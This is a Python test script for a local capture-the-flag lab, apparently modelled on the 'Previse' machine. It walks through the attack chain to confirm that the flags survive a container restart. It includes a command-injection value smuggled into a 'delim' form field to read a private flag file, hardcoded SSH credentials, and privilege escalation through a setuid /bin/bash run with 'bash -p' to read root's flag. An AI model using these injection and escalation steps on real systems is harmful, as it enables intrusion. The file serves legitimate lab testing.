#!/usr/bin/env python3
import json
import re
import zipfile
from io import BytesIO
from pathlib import Path

import paramiko
import requests

LAB = Path(__file__).resolve().parents[1]
BASE = "http://127.0.0.1:18080"
PASSWORD = "ilovecody112235!"
MANIFEST = json.loads((LAB / "flags/releases/0.1.0.json").read_text())
HTTP_RESPONSE_FLAG = MANIFEST["flags"]["http_response"]
BACKUP_FLAG = MANIFEST["flags"]["backup"]
WWW_DATA_FLAG = MANIFEST["flags"]["www_data"]
USER_FLAG = MANIFEST["flags"]["user"]
ROOT_FLAG = MANIFEST["flags"]["root"]


def main():
    protected = requests.get(BASE + "/accounts.php", allow_redirects=False, timeout=10)
    assert protected.status_code == 302
    assert HTTP_RESPONSE_FLAG in protected.text

    session = requests.Session()
    response = session.post(
        BASE + "/login.php",
        data={"username": "ttpwebtest", "password": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert response.status_code == 302
    assert session.cookies.get("PHPSESSID")

    files = session.get(BASE + "/files.php", timeout=10)
    assert files.status_code == 200 and "siteBackup.zip" in files.text
    backup_match = re.search(r'href="download.php\?file=(\d+)">siteBackup\.zip</a>', files.text)
    assert backup_match, "siteBackup.zip missing after restart"
    backup = session.get(BASE + "/download.php", params={"file": backup_match.group(1)}, timeout=15)
    assert backup.status_code == 200
    with zipfile.ZipFile(BytesIO(backup.content)) as archive:
        assert BACKUP_FLAG in archive.read("deployment-notes.txt").decode("utf-8")

    match = re.search(r'href="download.php\?file=(\d+)">proof\.php</a>', files.text)
    assert match, "uploaded file did not survive container restart"
    uploaded = session.get(BASE + "/download.php", params={"file": match.group(1)}, timeout=10)
    assert uploaded.status_code == 200
    assert uploaded.content == b"<?php echo 'UPLOAD_EXECUTED'; ?>"

    log_export = session.post(BASE + "/logs.php", data={"delim": "comma"}, timeout=15)
    assert log_export.status_code == 200 and b"ttpwebtest" in log_export.content
    service_flag = session.post(
        BASE + "/logs.php",
        data={"delim": "comma; cat /var/www/.private/processing.flag > /var/www/out.log"},
        timeout=15,
    )
    assert service_flag.status_code == 200
    assert service_flag.content.decode("utf-8").strip() == WWW_DATA_FLAG

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        "127.0.0.1",
        port=12222,
        username="m4lwhere",
        password=PASSWORD,
        timeout=10,
    )
    _, stdout, stderr = ssh.exec_command(
        "cat /home/m4lwhere/user.txt && stat -c '%U:%G:%a' /home/m4lwhere/user.txt && stat -c '%a %u %g' /bin/bash",
        timeout=10,
    )
    result = stdout.read().decode().splitlines()
    error = stderr.read().decode()
    assert result[0] == USER_FLAG, error
    assert result[1] == "m4lwhere:m4lwhere:400", result
    assert result[2] == "4755 0 0", result

    _, stdout, stderr = ssh.exec_command(
        "/bin/bash -p -c 'stat -c \"%U:%G:%a\" /root/root.txt /var/www/.private/processing.flag; cat /root/root.txt'",
        timeout=10,
    )
    root_result = stdout.read().decode().splitlines()
    assert root_result[0] == "root:root:600", root_result
    assert root_result[1] == "www-data:www-data:400", root_result
    assert root_result[2] == ROOT_FLAG, stderr.read().decode()
    ssh.close()
    print("Previse HTTP, backup, www-data, SSH and Root Flags survived container restart.")


if __name__ == "__main__":
    main()
